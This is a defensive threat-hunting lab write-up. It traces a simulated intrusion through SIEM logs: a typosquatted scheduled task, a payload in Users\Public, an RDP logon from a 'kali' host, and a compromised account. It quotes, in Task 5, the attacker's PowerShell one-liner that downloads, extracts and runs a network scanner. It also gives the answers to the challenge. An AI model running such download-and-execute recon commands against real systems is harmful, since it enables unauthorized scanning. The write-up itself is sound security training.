# TaskForce

<img src="assets/TaskForce.png" alt="TaskForce Logo" width="250">

| Investigation Details | |
| :--- | :--- |
| **Category** | *Threat Hunting* |
| **Difficulty** | *Easy* |
| **Solve Date** | *08/09/2026* |

---

## Scenario Overview

> Your organization, Alliance, recently set up a SIEM in the environment for better visibility and coverage. However, due to a lack of administrative staff and poor security hygiene, the environment is in disarray. The logging configuration is broken in some areas, logs are being overwritten, and new log sources are being added to the SIEM only gradually, creating a significant visibility gap.
>
> You have been given a threat hunt hypothesis as your first task.
>
> Hypothesis: A threat actor has established persistence on one or more hosts within the environment by creating or modifying a scheduled task with a name designed to blend in with legitimate Windows tasks. Given the degraded logging posture, the task may have gone undetected and could be actively executing a malicious payload.

---

## Task 1
**Starting from the given hypothesis, begin your threat hunt. What is the name of the task that seems out of place and appears benign or suspicious based on its naming convention?**

Since the hypothesis is about scheduled tasks, I went to Elastic Discover in ES|QL mode and stacked every task name by how many hosts it appears on (`COUNT_DISTINCT(agent.name)`), sorted ascending, with the time range set to the last year. Real Windows tasks live under `\Microsoft\Windows\` and show up across most hosts, so the rare names at the top of the list are the ones worth reading. Most of the rare root-level names look like admin housekeeping (`MorningReport`, `DesktopBackup`, `AntivirusUpdate`, and so on), but one stood out: `\SQLConnectvityCheck`. It's missing the "i" in "Connectivity", and the correctly spelled `\SQLConnectivityCheck` exists on two other hosts, so this looks like a typosquat of a legit admin task.

I later confirmed the legit one in a PowerShell 4104 script block on ALLIANCE-WS04 (2026-06-05 10:45:43 UTC). It's part of the admin's provisioning script and runs `Test-NetConnection` against ALLIANCE-CENTRA on port 1433 every two hours. The misspelled one only appears on ALLIANCE-CENTRAL, which is the SQL Server host.

![Task name stack](assets/task1.png)

**Answer:** `SQLConnectvityCheck`

---

## Task 2
**Due to poor configuration and inadequate log retention, the log sources may not contain direct evidence linking the scheduled task to its payload. Using process execution sources, identify an executable that appears out of place yet benign-looking, with a suspicious file path or naming convention suggestive of a connection to the identified scheduled task.**

First I searched the task name to see where it lives. The only hits are two Task Scheduler event 332 entries on ALLIANCE-CENTRAL (2026-06-15) saying the task didn't launch because no user was logged on. `ActionName` is null, so the logs never tell me what the task runs, which is exactly what the question warned about.

![Task Scheduler events](assets/task2.1.png)

ALLIANCE-CENTRAL has no Sysmon, so for process execution I used Security 4688 with the command line. Attackers love world-writable folders, so I filtered on `Users\Public`. That returned a short list: `FirefoxInstaller.exe` and `setup.exe` on June 9 around 13:18, then `SQLBackup.exe` at 22:37:53, which spawns `conhost.exe` and then relaunches itself. A SQL-themed "backup" tool echoing the task name, sitting in `Public\Pictures`, is something no real SQL software would do. Its creator process is `svchost.exe` and it ran in `john.shepard`'s session (Logon ID `0x601FC`), which is consistent with Task Scheduler, though not proof. `WerFault.exe` fires right after, pointing at PID 808 (`0x328`, the first SQLBackup instance), so it may have crashed.

To be upfront, this link is circumstantial. The execution is June 9, six days before the failed launches in the first screenshot, and no log ties the task's action to the binary.

![4688 on Users\Public](assets/task2.2.png)

**Answer:** `C:\Users\Public\Pictures\SQLBackup.exe`

---

## Task 3
**Now extending the hunt hypothesis to get to the root of the attack, trace back the source. You may have to rely on unconventional log sources and events due to missing log retention and misconfigured auditing in the network. When was the first malicious login observed in the environment?**

All times below are UTC.

This was the hardest task for me. There are no 4624 events anywhere after June 2, so I couldn't just read the logon off the Security log, and I spent a while ruling out the obvious sources:

- Windows logons from June 2 (4624, 4768, 4769): domain joins and users logging into their own machines, all from hosts already in the environment.
- Failed logons (4625): a single local mistyped password, followed by a success five seconds later.
- Anonymous NTLM logons on the DC: source IPs and workstation names matched known hosts.
- SSH root logins on the Linux servers: all from one source (`192.168.72.1`), with the same pattern from before the environment went live.
- SQL Server logins (event 18453): service accounts on local connections only.

What was left was network telemetry. Sysmon 3 (network connections) exists on the workstations, so I stacked connections to remote-access ports (22, 445, 3389, 5985) by source IP and destination, sorted by first seen. Almost everything is loopback or traffic from June 2 and 3, but one row sticks out: `192.168.72.131` connecting to ALLIANCE-WS07 on 3389 at 12:39:16 on June 9. It appears once, on the day of the attack. The row below it, WS07 opening RDP to ALLIANCE-CENTRAL at 12:57:50, looks like lateral movement.

![Remote access port stack](assets/task3.1.png)

Searching every log for that IP gives the inbound RDP connection, plus `netscan.exe` on WS07 probing `.131` (UDP 137, 5353, 161) later at 12:56, which fits a scanner sweeping the subnet.

![Search for 192.168.72.131](assets/task3.2.png)

The connection itself isn't the logon though, so I looked for what an RDP logon leaves behind on WS07. `LogonUI.exe` starts under `winlogon.exe` three times between 12:40:14 and 12:40:58, which is the login screen. Then at **12:41:09.821**, `rdpclip.exe` starts for `John.shepard` (Logon ID `0x7B9417`), launched by the Terminal Services `svchost.exe`. `rdpclip.exe` is the RDP clipboard process and only exists in RDP sessions. It's followed by `sihost.exe`, `userinit.exe` and `explorer.exe` within about eight seconds. Since the 4624 is missing, the first process of the session is the best timestamp I have, so the logon time is inferred, not read from a logon event.

![rdpclip.exe session start](assets/task3.3.png)

**Answer:** `2026-06-09 12:41:09`

---

## Task 4
**What is the hostname from which the login originated?**

Sysmon 3 had `SourceHostname: -` for the `.131` connection and there's no 4624 with a `Workstation Name`, so the hostname had to come from the session itself. When an RDP session is created, Windows writes the client's details into the user's `Volatile Environment` registry key, and Sysmon logs those writes (event 13). I searched WS07 for `clientname` and `volatile environment` around the logon. At 12:41:09.833, about 12 ms after `rdpclip.exe` started, `Volatile Environment\2\SESSIONNAME` is set to `RDP-Tcp#0` and `Volatile Environment\2\CLIENTNAME` is set to `kali`. My first attempt hid it because it hit the `LIMIT` with the other 10 `Volatile Environment` values written at the same instant, so I dropped the limit.

One caveat: `CLIENTNAME` is reported by the connecting RDP client, so it's trivially spoofable. It lines up with everything else here though, since it's the same session, timestamp and source.

![CLIENTNAME in Sysmon 13](assets/task4.png)

**Answer:** `kali`

---

## Task 5
**While tracing the lateral movement and initial access path, it is necessary to cover any other activity performed by malicious entities within the attack timeline on other systems in the network. What is the full command used to download and execute the tool used by the threat actor for initial reconnaissance?**

For recon, I'd already seen `netscan.exe` running from `C:\Users\Public\SoftPerfect\x86_64\` in Task 3 (SoftPerfect Network Scanner). The question is how it got there, so I searched WS07 for `softperfect` or `netscan` between the RDP logon (12:41) and the first `netscan.exe` network connection (12:55:48). PowerShell script block logging caught it at 12:55:13 as a 4104 event in `Microsoft-Windows-PowerShell/Operational`. It downloads `netscan_portable.zip` with `Invoke-WebRequest` into `C:\Users\Public`, extracts it to `C:\Users\Public\SoftPerfect`, and then runs `netscan.exe` from the `x86_64` folder. It uses `Users\Public` again, the same pattern as the payload folder on CENTRAL.

![PowerShell script block](assets/task5.png)

**Answer:** `$url = "https://www.softperfect.com/download/files/netscan_portable.zip"; $out = "C:\Users\Public\netscan_portable.zip"; Invoke-WebRequest -Uri $url -OutFile $out; Expand-Archive $out -DestinationPath "C:\Users\Public\SoftPerfect"; & "C:\Users\Public\SoftPerfect\x86_64\netscan.exe"`

---

## Task 6
**Which user account appears to be the source of compromise?**

Everything points to the same account. The `netscan.exe` network events on WS07 (TCP 443 at 12:55:48, then UDP probes at 12:55:56 onward) all show `User: ALLIANCE\john.shepard`. The RDP session from `kali` in Tasks 3 and 4 was also created for this account (shown as `John.shepard` in the 4688, matching what was typed at the login prompt). The payloads on CENTRAL (`FirefoxInstaller.exe`, `setup.exe`, `SQLBackup.exe`) ran in `john.shepard` sessions too. The logs don't show how the credentials were obtained, only that they were used.

![netscan.exe running as john.shepard](assets/task6.png)

**Answer:** `Alliance\John.Shepard`

---

## Summary

| Area | Finding |
| :--- | :--- |
| Persistence | `\SQLConnectvityCheck` on ALLIANCE-CENTRAL, a typosquat of the admin's `SQLConnectivityCheck` task. Task Scheduler logged two failed launches on 2026-06-15 (no user logged on) |
| Payload | `C:\Users\Public\Pictures\SQLBackup.exe` on ALLIANCE-CENTRAL (22:37:53 UTC, June 9), preceded by `FirefoxInstaller.exe` and `setup.exe` at about 13:18. The link to the task is circumstantial, since no log shows the task's action |
| Initial access | RDP from `192.168.72.131` to ALLIANCE-WS07 as `John.shepard`, with the session starting at 12:41:09 UTC on June 9 (inferred from `rdpclip.exe`) |
| Source host | `kali`, from the `CLIENTNAME` registry value of the RDP session (client-reported) |
| Reconnaissance | SoftPerfect Network Scanner downloaded, extracted and run through a PowerShell one-liner at 12:55:13 UTC, scanning the subnet from `C:\Users\Public\SoftPerfect\` |
| Lateral movement | WS07 opened RDP to ALLIANCE-CENTRAL at 12:57:50 UTC, about a minute after the scan. Missing logon events meant I couldn't tie it to a specific session |
| Compromised account | `ALLIANCE\john.shepard` |
| Visibility gaps | No 4624 after June 2, no Sysmon on ALLIANCE-CENTRAL, the task's action never logged. Process creation (4688), Sysmon 3/13 and PowerShell script block logging made up for it |
| MITRE ATT&CK mapping | T1078.002 (Valid Accounts: Domain Accounts), T1021.001 (Remote Services: RDP), T1053.005 (Scheduled Task), T1036.004 (Masquerade Task or Service), T1036.005 (Match Legitimate Name or Location), T1059.001 (PowerShell), T1105 (Ingress Tool Transfer), T1046 (Network Service Discovery) |